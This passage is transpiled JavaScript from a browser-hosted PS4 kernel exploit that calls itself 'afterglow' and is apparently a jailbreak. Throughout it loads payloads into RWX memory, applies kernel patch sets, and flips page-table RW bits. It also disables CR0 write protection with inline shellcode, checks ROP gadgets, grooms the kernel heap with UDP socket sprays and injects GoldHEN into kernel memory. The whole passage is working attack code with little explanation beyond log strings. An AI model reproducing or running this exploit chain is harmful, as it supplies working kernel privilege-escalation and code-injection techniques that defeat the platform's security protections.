            candidates = ["patchset-" + fwN + ".bin", "./src/kpatches/" + fwN + ".bin", "./patches/" + fwN + ".bin"];
            i = 0;
          case 2:
            if (!(i < candidates.length && !pset)) {
              _context16.n = 9;
              break;
            }
            _context16.p = 3;
            _context16.n = 4;
            return fetch(candidates[i] + "?_=" + BUILD, {
              cache: "no-store"
            });
          case 4:
            r2 = _context16.v;
            if (!r2.ok) {
              _context16.n = 6;
              break;
            }
            _t33 = Uint8Array;
            _context16.n = 5;
            return r2.arrayBuffer();
          case 5:
            _t34 = _context16.v;
            buf = new _t33(_t34);
            if (buf.length) {
              pset = buf;
              say("[g] patch set " + candidates[i] + ", " + buf.length + " bytes");
            }
          case 6:
            _context16.n = 8;
            break;
          case 7:
            _context16.p = 7;
            _t35 = _context16.v;
          case 8:
            i++;
            _context16.n = 2;
            break;
          case 9:
            _context16.n = 11;
            break;
          case 10:
            _context16.p = 10;
            _t36 = _context16.v;
          case 11:
            if (!(!pset || !pset.length)) {
              _context16.n = 12;
              break;
            }
            say("[g] no patch set for firmware " + FW_KEY + " -- GoldHEN will not be started without it");
            return _context16.a(2, false);
          case 12:
            if (!(pset.length > 1024 - 192)) {
              _context16.n = 13;
              break;
            }
            say("[g] the patch set does not fit in the body area");
            return _context16.a(2, false);
          case 13:
            wrbuf(plus(room, 192), pset);
            pr = c.callAddr(plus(room, GATE), [11, plus(room, 192)]);
            say("[g] [0] kernel patch set, " + pset.length + " bytes from the libc tail -> 0x" + (pr && pr.lo >>> 0 || 0).toString(16));
            try {
              if (typeof window.__fbNotify === "function") {
                window.__fbNotify("Patchs noyau appliqu\xE9s", pset.length + " octets \xB7 FW " + FW_KEY + " \xB7 GoldHEN pr\xEAt", "ok", 6e3);
              }
            } catch (e) {}
            return _context16.a(2, true);
        }
      }, _callee14, null, [[3, 7], [1, 10]]);
    }));
    return _runPatchSet.apply(this, arguments);
  }
  function loadPayload(_x0, _x1) {
    return _loadPayload.apply(this, arguments);
  }
  function _loadPayload() {
    _loadPayload = _asyncToGenerator(_regenerator().m(function _callee15(url, preloaded) {
      var c, blob, size, m, entry, o, lo, hi, k, _k29, _o13, _lo5, _hi4, _k30, _k31, q, SLOT_SHARED_WK, slot, fnr, fn, d, thr, rc, handle, started;
      return _regenerator().w(function (_context17) {
        while (1) switch (_context17.n) {
          case 0:
            c = host();
            blob = preloaded || null;
            if (!(blob === null)) {
              _context17.n = 2;
              break;
            }
            _context17.n = 1;
            return fetchBytes(url, "p");
          case 1:
            blob = _context17.v;
            if (!(blob === null)) {
              _context17.n = 2;
              break;
            }
            return _context17.a(2, false);
          case 2:
            if (blob.length) {
              _context17.n = 3;
              break;
            }
            say("[p] " + url + " is empty");
            return _context17.a(2, false);
          case 3:
            size = blob.length + 16383 & ~16383;
            m = sc(S.mmap, 0, size, 7, 4098, -1, 0);
            entry = v(m.lo, m.hi);
            if (!(m.i32 === -1 || entry.hi >>> 0 === 0)) {
              _context17.n = 4;
              break;
            }
            say("[p] mmap rwx failed, errno " + c.errno());
            return _context17.a(2, false);
          case 4:
            for (o = 0; o < blob.length; o += 8) {
              lo = 0, hi = 0;
              for (k = 0; k < 4; k++) lo |= (blob[o + k] || 0) << 8 * k;
              for (_k29 = 0; _k29 < 4; _k29++) hi |= (blob[o + 4 + _k29] || 0) << 8 * _k29;
              c.p.write8(plus(entry, o), v(lo >>> 0, hi >>> 0));
            }
            _o13 = 0;
          case 5:
            if (!(_o13 < blob.length)) {
              _context17.n = 7;
              break;
            }
            _lo5 = 0, _hi4 = 0;
            for (_k30 = 0; _k30 < 4; _k30++) _lo5 |= (blob[_o13 + _k30] || 0) << 8 * _k30;
            for (_k31 = 0; _k31 < 4; _k31++) _hi4 |= (blob[_o13 + 4 + _k31] || 0) << 8 * _k31;
            q = c.p.read8(plus(entry, _o13));
            if (!(q.low >>> 0 !== _lo5 >>> 0 || q.hi >>> 0 !== _hi4 >>> 0)) {
              _context17.n = 6;
              break;
            }
            say("[p] copy mismatch at 0x" + _o13.toString(16));
            return _context17.a(2, false);
          case 6:
            _o13 += 8;
            _context17.n = 5;
            break;
          case 7:
            SLOT_SHARED_WK = 63675392;
            slot = c.off && c.off.wk___imp_pthread_create !== void 0 ? c.off.wk___imp_pthread_create : SLOT_SHARED_WK;
            if (!(!c.webkitBase || !c.libkernelBase)) {
              _context17.n = 8;
              break;
            }
            say("[p] no module bases -- payload sits loaded at " + text(entry) + ", not started");
            return _context17.a(2, false);
          case 8:
            fnr = c.p.read8(c.webkitBase.add32(slot));
            fn = v(fnr.low, fnr.hi);
            d = (fn.hi - (c.libkernelBase.hi >>> 0)) * LOW + (fn.low - (c.libkernelBase.low >>> 0));
            if (!(fn.hi >>> 0 !== c.libkernelBase.hi >>> 0 || d <= 0 || d > 4194304)) {
              _context17.n = 9;
              break;
            }
            say("[p] slot +0x" + slot.toString(16) + " holds " + text(fn) + ", not inside libkernel " + text(c.libkernelBase) + " -- not calling it");
            return _context17.a(2, false);
          case 9:
            say("[p] pthread_create at " + text(fn) + " = libkernel +0x" + d.toString(16));
            thr = alloc(8);
            thr.u8.fill(0);
            rc = c.callAddr(fn, [thr.at, 0, entry, 0]).i32;
            handle = qAt(thr, 0);
            started = rc === 0 && handle.hi >>> 0 > 0;
            say("[p] " + blob.length + " bytes at " + text(entry) + ", thread rc=" + rc + (started ? " -- running" : " -- did NOT start"));
            return _context17.a(2, started);
        }
      }, _callee15);
    }));
    return _loadPayload.apply(this, arguments);
  }
  function kernelPreflight(k, kbase, kat) {
    var rd = function rd(a2) {
      try {
        return k.read_v(a2);
      } catch (e) {
        return null;
      }
    };
    var out = {
      ok: false,
      reasons: [],
      elf: false,
      anchor: false,
      gadget: false
    };
    var h = rd(kbase);
    if (!h) out.reasons.push("kernel base is not readable");else {
      var b = [h.low & 255, h.low >>> 8 & 255, h.low >>> 16 & 255, h.low >>> 24 & 255];
      out.elf = b[0] === 127 && b[1] === 69 && b[2] === 76 && b[3] === 70;
      if (!out.elf) out.reasons.push("no ELF magic at the computed base");
    }
    var a = rd(kat(K2.anchor));
    out.anchor = !!(a && a.low >>> 0 !== 0);
    if (!out.anchor) out.reasons.push("the anchor does not read as a lock");
    var g2 = rd(kat(K2.swap_rbp));
    if (g2) {
      var b1 = g2.low >>> 8 & 255,
        b2 = g2.low >>> 16 & 255;
      out.gadget = b1 === 149 && b2 === 195;
    }
    if (!out.gadget) out.reasons.push("the swap gadget is not xchg rbp,rax ; ret");
    out.ok = out.reasons.length === 0;
    return out;
  }
  function paddingRW(k, kbase) {
    var rd = function rd(a2) {
      return k.read_v(a2);
    };
    var kat = function kat(rva) {
      return plus(kbase, rva);
    };
    var g1 = rd(kat(PT.g1)),
      g2 = rd(kat(PT.g2));
    if (!g1 || !g2) {
      say("[rw] the dmap dwords are not readable");
      return false;
    }
    var a1 = g1.low >>> 0,
      a2v = g2.low >>> 0;
    var dmap = v((a2v & 3) * 1073741824 >>> 0, (4294934528 | a1 << 7 >>> 0 | a2v >>> 2) >>> 0);
    var kph = rd(kat(PT.kphys));
    if (!kph) {
      say("[rw] KPML4phys not readable");
      return false;
    }
    var p4 = v(dmap.low + kph.low >>> 0, dmap.hi + kph.hi + ((dmap.low >>> 0) + (kph.low >>> 0) > 4294967295 ? 1 : 0) >>> 0);
    var pm = rd(kat(PT.pmpml4));
    if (!pm || !same(pm, p4)) {
      say("[rw] kernel_pmap->pm_pml4 is " + (pm ? text(pm) : "unreadable") + ", the calculation says " + text(p4) + " -- nothing written");
      return false;
    }
    say("[rw] dmap " + text(dmap) + ", pml4 " + text(p4) + " confirmed against kernel_pmap");
    var target = kat(PT.padFrom);
    var i4 = target.hi >>> 7 & 511;
    var i3 = (target.low >>> 30 & 3 | (target.hi & 127) << 2) & 511;
    var i2 = target.low >>> 21 & 511;
    var viaDmap = function viaDmap(ent) {
      var pl = (ent.low & 4294963200) >>> 0,
        ph = (ent.hi & 1048575) >>> 0;
      return v(dmap.low + pl >>> 0, dmap.hi + ph + ((dmap.low >>> 0) + pl > 4294967295 ? 1 : 0) >>> 0);
    };
    var e4 = rd(plus(p4, i4 * 8));
    if (!e4 || (e4.low & 1) === 0) {
      say("[rw] pml4 entry " + i4 + " not present");
      return false;
    }
    var e3at = plus(viaDmap(e4), i3 * 8);
    var e3 = rd(e3at);
    if (!e3 || (e3.low & 1) === 0) {
      say("[rw] pdp entry " + i3 + " not present");
      return false;
    }
    if ((e3.low & 128) !== 0) {
      say("[rw] the pdp entry is a 1 GiB page -- not handled");
      return false;
    }
    var e2at = plus(viaDmap(e3), i2 * 8);
    var e2 = rd(e2at);
    if (!e2 || (e2.low & 1) === 0) {
      say("[rw] pd entry " + i2 + " not present");
      return false;
    }
    var big = (e2.low & 128) !== 0;
    if (!big) {
      say("[rw] the pd entry is not a large page -- the padding is split, not handled");
      return false;
    }
    if (PT.padFrom >>> 21 !== PT.padTo >>> 21) {
      say("[rw] the padding crosses a 2 MiB boundary -- one entry is not enough");
      return false;
    }
    if ((e2.low & 2) !== 0) {
      say("[rw] the padding already carries RW");
      return true;
    }
    if (!k.write_v(e2at, v((e2.low | 2) >>> 0, e2.hi))) {
      say("[rw] the page directory entry is not writable");
      return false;
    }
    var back = rd(e2at);
    if (!back || (back.low & 2) === 0) {
      say("[rw] the RW bit did not stick");
      return false;
    }
    say("[rw] RW set on the pd entry at " + text(e2at) + " -- the padding is writable");
    return true;
  }
  function loadGoldhen(_x10, _x11, _x12, _x13, _x14) {
    return _loadGoldhen.apply(this, arguments);
  }
  function _loadGoldhen() {
    _loadGoldhen = _asyncToGenerator(_regenerator().m(function _callee16(url, k, kbase, room, preloaded) {
      var c, blob, size, m, buf, o, r3, _o14, lo, hi, k2, _k32, gate, t, tram, b1, hex2, i32, q64, callAbs, wpOff, wpOn, fire, markClear, markRead, kb, cp, good, silent, n, rva, what, _o15, mk, rc;
      return _regenerator().w(function (_context18) {
        while (1) switch (_context18.n) {
          case 0:
            c = host();
            blob = preloaded || null;
            if (!(blob === null)) {
              _context18.n = 2;
              break;
            }
            _context18.n = 1;
            return fetchBytes(url, "g");
          case 1:
            blob = _context18.v;
            if (!(blob === null)) {
              _context18.n = 2;
              break;
            }
            return _context18.a(2, false);
          case 2:
            if (!(blob.length !== GH.nlOff + GH.nlLen)) {
              _context18.n = 3;
              break;
            }
            say("[g] " + blob.length + " bytes, expected " + (GH.nlOff + GH.nlLen) + " -- this is not the image this recipe describes");
            return _context18.a(2, false);
          case 3:
            size = blob.length + 20479 & ~4095;
            m = sc(S.mmap, 0, size + 4096, 3, 4098, -1, 0);
            buf = v(m.lo, m.hi);
            if (!(m.i32 === -1 || buf.hi >>> 0 === 0)) {
              _context18.n = 4;
              break;
            }
            say("[g] mmap failed, errno " + c.errno());
            return _context18.a(2, false);
          case 4:
            for (o = 0; o <= size; o += 4096) wr4(plus(buf, o), 0);
            if (!(sc(S.mprotect, buf, size + 4096, 7).i32 !== 0)) {
              _context18.n = 5;
              break;
            }
            say("[g] mprotect rwx failed, errno " + c.errno());
            return _context18.a(2, false);
          case 5:
            codeAt(buf, GH.tor).hex("4831c0").hex("4989ca").hex("0f05").hex("c3");
            codeAt(buf, GH.tram + 512).hex("c3");
            r3 = c.callAddr(plus(buf, GH.tram + 512), []);
            if (!(r3 === void 0 || r3 === null)) {
              _context18.n = 6;
              break;
            }
            say("[g] the trampoline page does not execute even in ring 3 -- stopping");
            return _context18.a(2, false);
          case 6:
            say("[g] trampoline page executes in ring 3, so ring 0 may follow");
            for (_o14 = 0; _o14 < blob.length; _o14 += 8) {
              lo = 0, hi = 0;
              for (k2 = 0; k2 < 4; k2++) lo |= (blob[_o14 + k2] || 0) << 8 * k2;
              for (_k32 = 0; _k32 < 4; _k32++) hi |= (blob[_o14 + 4 + _k32] || 0) << 8 * _k32;
              c.p.write8(plus(buf, _o14), v(lo >>> 0, hi >>> 0));
            }
            say("[g] " + blob.length + " bytes at " + text(buf));
            gate = codeAt(buf, GH.tor);
            gate.hex("4831c0").hex("4989ca").hex("0f05").hex("c3");
            t = null;
            tram = {
              n: 0
            };
            b1 = function b1(x) {
              wr1(plus(buf, GH.tram + tram.n), x);
              tram.n++;
            };
            hex2 = function hex2(h) {
              var u = unhex(h);
              for (var i = 0; i < u.length; i++) b1(u[i]);
            };
            i32 = function i32(n) {
              for (var _k33 = 0; _k33 < 4; _k33++) b1(Math.floor(n / Math.pow(256, _k33)) % 256);
            };
            q64 = function q64(q) {
              i32(q.low >>> 0);
              i32(q.hi >>> 0);
            };
            callAbs = function callAbs(rva) {
              hex2("48b8");
              q64(plus(t, rva));
              hex2("ffd0");
            };
            wpOff = function wpOff() {
              hex2("0f20c0");
              hex2("4825");
              i32(4294901759);
              hex2("0f22c0");
            };
            wpOn = function wpOn() {
              hex2("0f20c0");
              hex2("480d");
              i32(65536);
              hex2("0f22c0");
            };
            fire = function fire() {
              var r = c.callAddr(plus(buf, GH.tor), [11, plus(buf, GH.tram)]);
              return r.lo >>> 0;
            };
            markClear = function markClear(s2) {
              wr4(plus(buf, GH.mark + s2 * 8), 3735928559);
              wr4(plus(buf, GH.mark + s2 * 8 + 4), 3735928559);
            };
            markRead = function markRead(s2) {
              return [rd4(plus(buf, GH.mark + s2 * 8)), rd4(plus(buf, GH.mark + s2 * 8 + 4))];
            };
            _context18.n = 7;
            return runPatchSet(room);
          case 7:
            if (_context18.v) {
              _context18.n = 8;
              break;
            }
            return _context18.a(2, false);
          case 8:
            kb = kbase;
            t = plus(kb, GH.rvaPad);
            wr8(plus(buf, GH.kptr), plus(kb, GH.rvaKmem));
            say("[g] kernel base " + text(kb) + " (from the exploit), padding " + text(t));
            if (paddingRW(k, kb)) {
              _context18.n = 9;
              break;
            }
            say("[g] stopping: the padding would stay read only");
            return _context18.a(2, false);
          case 9:
            tram.n = 0;
            wpOff();
            hex2("48be");
            q64(plus(buf, GH.nlOff));
            hex2("48bf");
            q64(t);
            hex2("b9");
            i32(GH.nlLen);
            hex2("fc");
            hex2("f3a4");
            wpOn();
            hex2("b8");
            i32(22360);
            hex2("c3");
            cp = fire();
            if (!(cp !== 22360)) {
              _context18.n = 10;
              break;
            }
            say("[g] copy into the padding returned 0x" + cp.toString(16));
            return _context18.a(2, false);
          case 10:
            say("[g] [3] " + GH.nlLen + " bytes into the padding");
            good = 0, silent = 0;
            for (n = 0; n < GH_STEPS.length; n++) {
              rva = GH_STEPS[n][0], what = GH_STEPS[n][1], _o15 = GH_STEPS[n][2] || {};
              markClear(0);
              tram.n = 0;
              wpOff();
              if (_o15.rdi !== void 0) {
                hex2("48bf");
                q64(plus(t, _o15.rdi));
              }
              if (_o15.esi !== void 0) {
                hex2("be");
                i32(_o15.esi);
              }
              hex2("31c0");
              if (_o15.ptr) {
                hex2("48b8");
                q64(plus(t, rva));
                hex2("488b00");
                hex2("ffd0");
              } else callAbs(rva);
              hex2("4898");
              hex2("48b9");
              q64(plus(buf, GH.mark));
              hex2("488901");
              wpOn();
              hex2("31c0");
              hex2("c3");
              fire();
              mk = markRead(0);
              if (mk[1] === 3735928559) {
                say("[g] [" + (n + 1) + "] 0x" + rva.toString(16) + " did NOT come back -- " + what);
                silent++;
              } else {
                rc = mk[0];
                if (mk[1] === 4294967295) rc = mk[0] - 4294967296;
                good++;
                if (rc !== 0) say("[g] [" + (n + 1) + "] 0x" + rva.toString(16) + " rc=" + rc + (rc === 3 ? " (target already injected)" : ""));
              }
            }
            say("[g] " + good + " of " + GH_STEPS.length + " calls returned, " + silent + " silent");
            return _context18.a(2, silent === 0);
        }
      }, _callee16);
    }));
    return _loadGoldhen.apply(this, arguments);
  }
  function rehangRing0(k, room, ofs, list, from, copy) {
    if (!list.length || list.length > 256 || !from) return null;
    for (var i = 0; i < list.length; i++) wr4(plus(room, STAGE + i * 4), list[i]);
    var c = k.begin();
    c.hex("31c0");
    c.hex("48be").qw(plus(room, STAGE));
    c.hex("48b9").qw(splitNum(list.length));
    c.hex("49b8").qw(ofs);
    c.hex("49b9").qw(from);
    c.hex("49ba").qw(copy);
    c.hex("4885c9").hex("7421").hex("486316").hex("4883c604").hex("48ffc9");
    c.hex("4d8b1cd0").hex("4d85db").hex("74e8").hex("4d394b08").hex("75e2");
    c.hex("4d895308").hex("ffc0").hex("ebda");
    c.hex("48ba").qw(plus(room, OUT)).hex("488902");
    if (!k.run()) return null;
    return rd4(plus(room, OUT));
  }
  function countOffRing0(k, room, ofs, list, copy) {
    if (!list.length || list.length > 256) return null;
    for (var i = 0; i < list.length; i++) wr4(plus(room, STAGE + i * 4), list[i]);
    var c = k.begin();
    c.hex("31c0");
    c.hex("48be").qw(plus(room, STAGE));
    c.hex("48b9").qw(splitNum(list.length));
    c.hex("49b8").qw(ofs);
    c.hex("49ba").qw(copy);
    c.hex("4885c9").hex("741d").hex("486316").hex("4883c604").hex("48ffc9");
    c.hex("4d8b1cd0").hex("4d85db").hex("7406").hex("4d395308").hex("74e2");
    c.hex("ffc0").hex("ebde");
    c.hex("48ba").qw(plus(room, OUT)).hex("488902");
    if (!k.run()) return null;
    return rd4(plus(room, OUT));
  }
  function teardown(k, kbase, ofs, devs, queues, room) {
    var kat = function kat(rva) {
      return plus(kbase, rva);
    };
    var fileOf = function fileOf(fd) {
      return k.read_v(plus(ofs, fd * 8));
    };
    var stub = kat(PADDING + OFF_STUB);
    var dtab = kat(PADDING + OFF_DEVS);
    var qtab = kat(PADDING + OFF_QUEUES);
    say("[t] reading the padding at " + text(stub));
    var there = k.read_v(stub);
    if (!there) {
      say("[t] kernel text not readable at " + text(stub));
      return false;
    }
    say("[t] it holds " + text(there));
    if (there.low >>> 0 === RET0 >>> 0) {
      say("[t] the stub is already there from an earlier run");
    } else if (isZero(there)) {
      if (!k.write_v(stub, v(RET0, 0))) {
        say("[t] kernel text not writable");
        return false;
      }
      var back = k.read_v(stub);
      if (!back || back.low >>> 0 !== RET0 >>> 0) {
        say("[t] the stub did not stick");
        return false;
      }
    } else {
      say("[t] something else is at " + text(stub) + ": " + text(there));
      return false;
    }
    var clone = function clone(from, to, what) {
      for (var i = 0; i <= 10; i++) {
        var q = k.read_v(plus(from, i * 8));
        if (!q) {
          say("[t] " + what + " unreadable at +0x" + (i * 8).toString(16));
          return false;
        }
        if (i === 7) q = stub;
        if (!k.write_v(plus(to, i * 8), q)) {
          say("[t] " + what + " not writable");
          return false;
        }
      }
      var c = k.read_v(plus(to, 56));
      return c !== null && same(c, stub);
    };
    var original = function original(list, copy) {
      for (var i = 0; i < list.length; i++) {
        var f = fileOf(list[i]);
        if (f && inHeap(f)) {
          var cur = k.read_v(plus(f, 8));
          if (cur && inText(cur) && !same(cur, copy)) return cur;
        }
      }
      return null;
    };
    var ready = function ready(copy) {
      var c = k.read_v(plus(copy, 56));
      return c !== null && same(c, stub);
    };
    var rehang = function rehang(list, from, copy) {
      var moved2 = 0;
      for (var i = 0; i < list.length; i++) {
        var f = fileOf(list[i]);
        var cur = f && inHeap(f) ? k.read_v(plus(f, 8)) : null;
        if (cur && same(cur, copy)) moved2++;else if (cur && from && same(cur, from) && k.write_v(plus(f, 8), copy)) moved2++;
      }
      return moved2;
    };
    say("[t] looking for the device table across " + devs.length + " handles");
    var devOps = original(devs, dtab);
    if (devOps) {
      if (!ready(dtab) && !clone(devOps, dtab, "device table")) return false;
    } else if (!ready(dtab)) {
      say("[t] no device table to copy -- nothing done");
      return false;
    }
    var moved = rehangRing0(k, room, ofs, devs, devOps, dtab);
    if (moved === null) {
      say("[t] rehanging one at a time");
      moved = rehang(devs, devOps, dtab);
    }
    say("[t] " + moved + " of " + devs.length + " handles on the copy");
    var movedq = 0;
    if (queues && queues.length) {
      var qOps = original(queues, qtab);
      if (qOps && !same(qOps, devOps || qtab)) {
        if (ready(qtab) || clone(qOps, qtab, "queue table")) movedq = rehang(queues, qOps, qtab);
      } else if (ready(qtab)) movedq = queues.length;
    }
    say("[t] " + movedq + " of " + (queues ? queues.length : 0) + " queues on the copy");
    var notes = 0;
    for (var i = 0; queues && i < queues.length; i++) {
      var f = fileOf(queues[i]);
      if (!f || !inHeap(f)) continue;
      var kq = k.read_v(f);
      if (!kq || !inHeap(kq)) continue;
      var w = k.read_v(plus(kq, 160));
      if (!w) continue;
      if (w.hi >>> 0 !== 0) {
        if (k.write_v(plus(kq, 160), v(w.low, 0))) notes++;
      } else notes++;
    }
    say("[t] note lists emptied on " + notes + " of " + (queues ? queues.length : 0) + " queues");
    var left = countOffRing0(k, room, ofs, devs, dtab);
    if (left === null) {
      left = 0;
      for (var _i29 = 0; _i29 < devs.length; _i29++) {
        var _f = fileOf(devs[_i29]);
        var cur = _f && inHeap(_f) ? k.read_v(plus(_f, 8)) : null;
        if (!(cur && same(cur, dtab))) left++;
      }
    }
    if (left === 0 && moved > 0) {
      say("[t] all " + devs.length + " handles are on the copy");
      return true;
    }
    say("[t] " + left + " handles are still on the original -- the page must not go away");
    return false;
  }
  function _probeAfterglow(ctx2) {
    STATE2.ctx = ctx2;
    if (!setFirmware(ctx2.fw)) {
      ctx2.mark("AG", "no kernel stage for firmware " + ctx2.fw + " -- refusing");
      return {
        ok: false,
        reasons: ["unsupported firmware " + ctx2.fw]
      };
    }
    var out = {
      ok: false,
      reasons: []
    };
    var no = function no(why) {
      out.reasons.push(why);
    };
    var noStub = seedStubs();
    out.stubs = noStub.length ? "missing " + noStub.join(",") : "all resolved";
    if (noStub.length) no("no libkernel stub for syscall " + noStub.join(","));
    var lib = findLib("libSceLibcInternal.sprx");
    if (!lib.base) {
      var m = findLibByShape();
      if (m.base) {
        lib = {
          base: m.base,
          at: "gadget shape",
          count: lib.count,
          seen: lib.seen
        };
      } else say("AG libc: " + m.note + " | entries=" + m.entries + " first=[" + m.first.join(" ") + "]");
    }
    var libc = lib.base;
    out.libc = libc ? text(libc) + " via " + lib.at : "not found";
    out.modules = lib.count;
    if (!libc) {
      no(lib.note || "libSceLibcInternal is not mapped");
      say("probe: stubs=" + out.stubs + " modules=" + lib.count + " rv=" + lib.rv + " seen=[" + lib.seen.join(" ") + "] -- " + out.reasons.join("; "));
      return out;
    }
    var missing = null;
    for (var name in GADGETS) {
      var want = unhex(GADGETS[name][1]);
      if (!sameBytes3(rdbuf(plus(libc, GADGETS[name][0]), want.length), want)) {
        missing = name;
        break;
      }
    }
    out.gadgets = missing ? "missing " + missing : "all present";
    if (missing) no("gadget " + missing + " is missing -- different libc build");
    var dirty = 0;
    for (var off = 0; off <= HOST.last - HOST.free - 4; off += 4) {
      if (rd4(plus(libc, HOST.free + off)) !== 0) dirty++;
    }
    out.tail = HOST.last - HOST.free + " bytes, " + dirty + " dwords non zero";
    if (dirty) no("the spare room behind libc is occupied");
    var node = null;
    for (var i = 0; i < PROBE_NODES.length; i++) {
      var fd = sc(S.open, cstr(PROBE_NODES[i]).at, 0).i32;
      if (fd >= 0) {
        node = PROBE_NODES[i];
        break;
      }
    }
    out.probeNode = node;
    if (!node) no("no usable device node for the probe descriptor");
    var held = [];
    for (var _i30 = 0; _i30 < 20; _i30++) {
      var _fd5 = sc(S.open, cstr("/dev/apm").at, 0).i32;
      if (_fd5 < 0) break;
      held.push(_fd5);
    }
    out.apm = held.length ? held.length + " clones held" : "refused, errno " + host().errno();
    if (!held.length) no("/dev/apm cannot be opened in this sandbox");
    var open = [],
      refused = [];
    for (var u = 0; u < 32; u++) {
      var _fd6 = sc(S.open, cstr("/dev/apm" + u).at, 0).i32;
      if (_fd6 >= 0) {
        open.push(u);
        sc(S.close, _fd6);
      } else if (refused.length < 3) refused.push(u + ":e" + host().errno());
    }
    out.units = open.length;
    out.unitList = open.length ? open.join(",") : "none";
    out.unitRefused = refused.join(" ") || "-";
    if (open.length < 3) no("only " + open.length + " apm units with " + held.length + " clones held");
    var pin = pinCore();
    out.pin = pin.ok ? "core " + pin.core + " of [" + pin.allowed + "]" : "FAILED: " + pin.note;
    if (!pin.ok) no("cannot pin to a cpu: " + pin.note);
    var socks = [];
    for (var _i31 = 0; _i31 < TUNE.sprays; _i31++) {
      var _fd7 = sc(S.socket, 2, 2, 0).i32;
      if (_fd7 < 0) break;
      socks.push(_fd7);
    }
    out.udp = socks.length;
    if (socks.length) {
      var body = alloc(TUNE.object);
      body.u8.fill(0);
      var req = alloc(40);
      req.dv.setUint32(0, 1, true);
      pokeAt(req, 8, alloc(16).at);
      req.dv.setUint32(16, 16, true);
      pokeAt(req, 24, body.at);
      req.dv.setUint32(32, TUNE.object, true);
      var stub = stubFor(S.setsockopt);
      var nb = host().prepareMany && host().runPrepared && stub ? STATE2.batch || TUNE.batch : 0;
      var t0, t1;
      if (nb) {
        var calls = [];
        for (var _i32 = 0; _i32 < socks.length; _i32++) calls.push([stub, [socks[_i32], 17, 128, req.at, 40]]);
        var prepared = [];
        for (var _i33 = 0; _i33 < calls.length; _i33 += nb) {
          try {
            prepared.push(host().prepareMany(calls.slice(_i33, _i33 + nb)));
          } catch (e) {
            prepared.length = 0;
            break;
          }
        }
        if (prepared.length) {
          host().runPrepared(prepared[0]);
          t0 = performance.now();
          for (var _i34 = 0; _i34 < prepared.length; _i34++) host().runPrepared(prepared[_i34]);
          t1 = performance.now();
          out.window = (t1 - t0).toFixed(2) + " ms in " + prepared.length + " entries";
        }
      }
      if (out.window === void 0) {
        t0 = typeof performance !== "undefined" ? performance.now() : Date.now();
        for (var _i35 = 0; _i35 < socks.length; _i35++) sc(S.setsockopt, socks[_i35], 17, 128, req.at, 40);
        t1 = typeof performance !== "undefined" ? performance.now() : Date.now();
        out.window = (t1 - t0).toFixed(1) + " ms, one entry each (no batching)";
      }
    } else out.window = "not measured";
    for (var _i36 = 0; _i36 < socks.length; _i36++) sc(S.close, socks[_i36]);
    if (socks.length < TUNE.sprays) {
      no("only " + socks.length + " udp sockets, " + TUNE.sprays + " is a hard floor");
    }
    out.ok = out.reasons.length === 0;
    say("probe libc   " + out.libc);
    say("probe gadget " + out.gadgets + ", tail " + out.tail);
    say("probe apm    " + out.apm + ", node " + out.probeNode);
    say("probe units  " + out.units + " open: " + out.unitList);
    say("probe refused " + out.unitRefused);
    say("probe pin    " + out.pin);
    say("probe window " + out.window);
    say("probe UDP    " + out.udp + " of " + TUNE.sprays + " needed");
    say("probe SHOTS  " + out.units + " units, a run needs 3");
    if (out.ok) say("probe VERDICT usable");else for (var _i37 = 0; _i37 < out.reasons.length; _i37++) say("probe BLOCKED " + out.reasons[_i37]);
    return out;
  }
  function attempt(_x15, _x16) {
    return _attempt.apply(this, arguments);
  }
  function _attempt() {
    _attempt = _asyncToGenerator(_regenerator().m(function _callee17(ctx2, opts) {
      var missing, pin, m0, payload_path, blob, lib, libc, gad, name, want2, at, shot, hostPage, hostFree, kbase, win, r, _at4, found, _off, a, b, c2, d, voted, mark, tally, _off2, _a, _b3, best, top, second, _b4, n, kat, pf, probe, node, i, _off3, reach, _i70, a0, b0, above, below, note, ftab, maps, merged, walkLoop, r2, file, ops, sane, k2, r2b, hit, walked, _k34, from, upto, _above, _below, rights, locked, here, now, ceiling, widened, wRights, wTable, r3, boot, m1, before, m2, after, k, thread, gated, wOld, base2, failOut, done, failed2, _i71, bytes, got, proc, fdt, ofs, ucred, z4, offs, _i72, prison0, caps, rootvnode, iface, want, mode, _blob, _t37, _t38, _t39, _t40;
      return _regenerator().w(function (_context19) {
        while (1) switch (_context19.n) {
          case 0:
            STATE2.ctx = ctx2;
            opts = opts || {};
            STATE2.retry = false;
            say("afterglow -- ps4 kernel exploit, firmware " + FW_KEY + " (raw13 host)");
            missing = seedStubs();
            if (!missing.length) {
              _context19.n = 1;
              break;
            }
            say("  no libkernel stub for syscall " + missing.join(",") + " -- stopping here");
            return _context19.a(2, false);
          case 1:
            pin = pinCore();
            if (pin.ok) {
              _context19.n = 2;
              break;
            }
            say("  cpu pin failed (" + pin.note + ") -- refusing to go on.");
            say("  Unpinned, the free and the refill land in different per cpu buckets,");
            say("  the hole is filled by somebody else, and ring 0 continues on that");
            say("  stranger's stack pointer. That is a dead console, not a bad run.");
            return _context19.a(2, false);
          case 2:
            say("  pinned to core " + pin.core + " of [" + pin.allowed + "]");
            m0 = sc(S.mmap, 0, 16384, 3, 4098, -1, 0);
            if (!(m0.i32 !== -1 && sc(S.mprotect, v(m0.lo, m0.hi), 16384, 7).i32 === 0)) {
              _context19.n = 5;
              break;
            }
            say("  this kernel is already open -- a run has succeeded on this boot.");
            say("  Not firing again; reboot the console for a fresh one.");
            try {
              if (typeof window.__fbShowWelcomeNow === "function") window.__fbShowWelcomeNow();
            } catch (eW) {}
            payload_path = sessionStorage.getItem("payload_path");
            _context19.n = 3;
            return fetchBytes(payload_path, "p");
          case 3:
            blob = _context19.v;
            _context19.n = 4;
            return loadPayload(payload_path, blob);
          case 4:
            say("  Payload loaded successfully!");
            window.jailbreakSuccess();
            return _context19.a(2, false);
          case 5:
            lib = findLib("libSceLibcInternal.sprx");
            if (!lib.base) lib = findLibByShape();
            libc = lib.base;
            if (libc) {
              _context19.n = 6;
              break;
            }
            say("  " + (lib.note || "libc is not mapped"));
            return _context19.a(2, false);
          case 6:
            gad = {};
            _t37 = _regeneratorKeys(GADGETS);
          case 7:
            if ((_t38 = _t37()).done) {
              _context19.n = 9;
              break;
            }
            name = _t38.value;
            want2 = unhex(GADGETS[name][1]);
            at = plus(libc, GADGETS[name][0]);
            if (sameBytes3(rdbuf(at, want2.length), want2)) {
              _context19.n = 8;
              break;
            }
            say("  gadget " + name + " is missing -- this is not the libc build we know");
            return _context19.a(2, false);
          case 8:
            gad[name] = at;
            _context19.n = 7;
            break;
          case 9:
            shot = shooter(gad);
            hostPage = plus(libc, HOST.page), hostFree = plus(libc, HOST.free);
            kbase = STATE2.base;
            if (!kbase) {
              _context19.n = 10;
